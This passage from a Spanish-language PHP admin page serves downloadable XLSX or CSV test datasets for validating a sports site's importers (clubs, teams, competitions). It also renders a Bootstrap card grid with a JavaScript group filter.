            . '<Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet" Target="worksheets/sheet1.xml"/>'
            . '<Relationship Id="rId2" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/sharedStrings" Target="sharedStrings.xml"/>'
            . '</Relationships>',
        'xl/sharedStrings.xml' => '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            . '<sst xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main" count="' . $totalStrings . '" uniqueCount="' . $totalStrings . '">'
            . $xmlItemsSst . '</sst>',
        'xl/worksheets/sheet1.xml' => '<?xml version="1.0" encoding="UTF-8" standalone="yes"?>'
            . '<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main">'
            . '<sheetData>' . $xmlFilas . '</sheetData>'
            . '</worksheet>'
    ];

    return construir_binario_xlsx($archivos);
}

// Procesar descarga directa si se solicita por GET
$tipoSolicitado = (string)($_GET['descargar'] ?? '');
$formato        = (($_GET['fmt'] ?? 'xlsx') === 'csv') ? 'csv' : 'xlsx';

if (isset($datasets[$tipoSolicitado])) {
    $ds = $datasets[$tipoSolicitado];
    $nombreSeguro = preg_replace('/[^a-zA-Z0-9_\-]/', '', $ds['archivo']) ?: 'prueba_fmru';

    while (ob_get_level() > 0) {
        ob_end_clean();
    }

    header('X-Content-Type-Options: nosniff');
    header('Cache-Control: no-store, no-cache, must-revalidate');

    if ($formato === 'xlsx') {
        $binario = generar_libro_xlsx($ds['columnas'], $ds['filas']);
        header('Content-Type: application/vnd.openxmlformats-officedocument.spreadsheetml.sheet');
        header('Content-Disposition: attachment; filename="' . $nombreSeguro . '.xlsx"');
        header('Content-Length: ' . strlen($binario));
        echo $binario;
        exit;
    }

    header('Content-Type: text/csv; charset=utf-8');
    header('Content-Disposition: attachment; filename="' . $nombreSeguro . '.csv"');
    $out = fopen('php://output', 'wb');
    fwrite($out, "\xEF\xBB\xBF");
    fputcsv($out, $ds['columnas'], ',', '"', '');
    foreach ($ds['filas'] as $fila) {
        fputcsv($out, $fila, ',', '"', '');
    }
    fclose($out);
    exit;
}

$custom_title = 'Archivos Excel de Prueba';
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title><?= e($custom_title) ?> | Admin FMRU</title>
    <link href="https://fonts.googleapis.com/css2?family=Open+Sans:wght@400;600;800&display=swap" rel="stylesheet">
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/css/bootstrap.min.css" rel="stylesheet">
    <link href="https://cdn.jsdelivr.net/npm/bootstrap-icons@1.11.3/font/bootstrap-icons.min.css" rel="stylesheet">
    <link href="css/admin.css" rel="stylesheet">
</head>
<body class="admin-panel">
<div class="d-flex">
    <?php include __DIR__ . '/partials/sidebar.php'; ?>
    <div class="flex-grow-1">
        <?php include __DIR__ . '/partials/topbar.php'; ?>

        <div class="container-fluid p-4">
            <div class="d-flex flex-wrap justify-content-between align-items-center gap-2 mb-4">
                <div>
                    <h3 class="fw-bold mb-1" style="color: #bf2333;">Generador de Archivos Excel de Prueba</h3>
                    <p class="text-muted small mb-0">
                        Descarga archivos <strong>.xlsx</strong> nativos de Excel o <strong>.csv</strong> con datos reales para validar los importadores.
                        <span class="text-danger fw-semibold">Recuerda eliminar este archivo antes de pasar a producción.</span>
                    </p>
                </div>
                <div class="d-flex flex-wrap gap-2">
                    <a href="club_form.php" class="btn btn-success btn-sm fw-bold" style="background-color: #116436; border-color: #116436;">
                        <i class="bi bi-diagram-3-fill me-1"></i> Ir a Clubes (Masivo)
                    </a>
                    <a href="editar_serpientes.php" class="btn btn-dark btn-sm fw-bold">
                        <i class="bi bi-flag-fill me-1"></i> Ir a Serpientes
                    </a>
                    <a href="editar_competencias.php" class="btn btn-outline-dark btn-sm fw-bold">
                        <i class="bi bi-trophy me-1"></i> Ir a Competencias
                    </a>
                </div>
            </div>

            <!-- Filtro rápido por sección (Bootstrap 5.3) -->
            <div class="d-flex flex-wrap gap-2 mb-4" id="filtroGruposExcel" role="group" aria-label="Filtrar archivos de prueba">
                <button type="button" class="btn btn-sm btn-outline-dark rounded-pill px-3 fw-semibold active" data-grupo="todos">Todos (<?= count($datasets) ?>)</button>
                <button type="button" class="btn btn-sm btn-outline-success rounded-pill px-3 fw-semibold" data-grupo="clubes">Clubes (2 Reg. + Par Completo)</button>
                <button type="button" class="btn btn-sm btn-outline-success rounded-pill px-3 fw-semibold" data-grupo="nuestras_serpientes">Nuestras Serpientes (XV y 7s)</button>
                <button type="button" class="btn btn-sm btn-outline-secondary rounded-pill px-3 fw-semibold" data-grupo="participaciones">Últimas Participaciones</button>
                <button type="button" class="btn btn-sm btn-outline-primary rounded-pill px-3 fw-semibold" data-grupo="competencias">Competencias (XVs)</button>
                <button type="button" class="btn btn-sm btn-outline-warning text-dark rounded-pill px-3 fw-semibold" data-grupo="owasp">Auditoría OWASP</button>
            </div>

            <div class="row g-4" id="gridDatasetsExcel">
                <?php foreach ($datasets as $clave => $info): ?>
                <div class="col-lg-6 dataset-card-col" data-grupo="<?= e($info['grupo']) ?>">
                    <div class="card border-0 shadow-sm h-100">
                        <div class="card-body p-4 d-flex flex-column">
                            <div class="d-flex justify-content-between align-items-center gap-2 mb-2">
                                <span class="badge bg-light text-secondary border"><?= e($info['destino']) ?></span>
                                <span class="badge rounded-pill <?= e($info['badge_cl']) ?>"><?= count($info['filas']) ?> filas</span>
                            </div>
                            <h5 class="fw-bold text-dark mb-2"><?= e($info['titulo']) ?></h5>
                            <p class="text-muted small mb-3">
                                Columnas: <code><?= e(implode(' | ', $info['columnas'])) ?></code>
                            </p>
                            <div class="mt-auto d-flex flex-wrap gap-2">
                                <a href="?descargar=<?= urlencode($clave) ?>&fmt=xlsx" class="btn btn-success btn-sm fw-bold" style="background-color: #116436; border-color: #116436;">
                                    <i class="bi bi-file-earmark-excel-fill me-1"></i> Descargar Excel (.xlsx)
                                </a>
                                <a href="?descargar=<?= urlencode($clave) ?>&fmt=csv" class="btn btn-outline-secondary btn-sm fw-semibold">
                                    <i class="bi bi-filetype-csv me-1"></i> Descargar CSV (.csv)
                                </a>
                            </div>
                        </div>h
                    </div>
                </div>
                <?php endforeach; ?>
            </div>
        </div>
    </div>
</div>

<script>
document.addEventListener('DOMContentLoaded', function () {
    const botones = document.querySelectorAll('#filtroGruposExcel button[data-grupo]');
    const cards   = document.querySelectorAll('#gridDatasetsExcel .dataset-card-col');

    botones.forEach(function (btn) {
        btn.addEventListener('click', function () {
            const grupo = btn.getAttribute('data-grupo');
            botones.forEach(b => b.classList.remove('active'));
            btn.classList.add('active');

            cards.forEach(function (card) {
                const coincide = (grupo === 'todos' || card.getAttribute('data-grupo') === grupo);
                card.classList.toggle('d-none', !coincide);
            });
        });
    });
});
</script>
</body>
</html>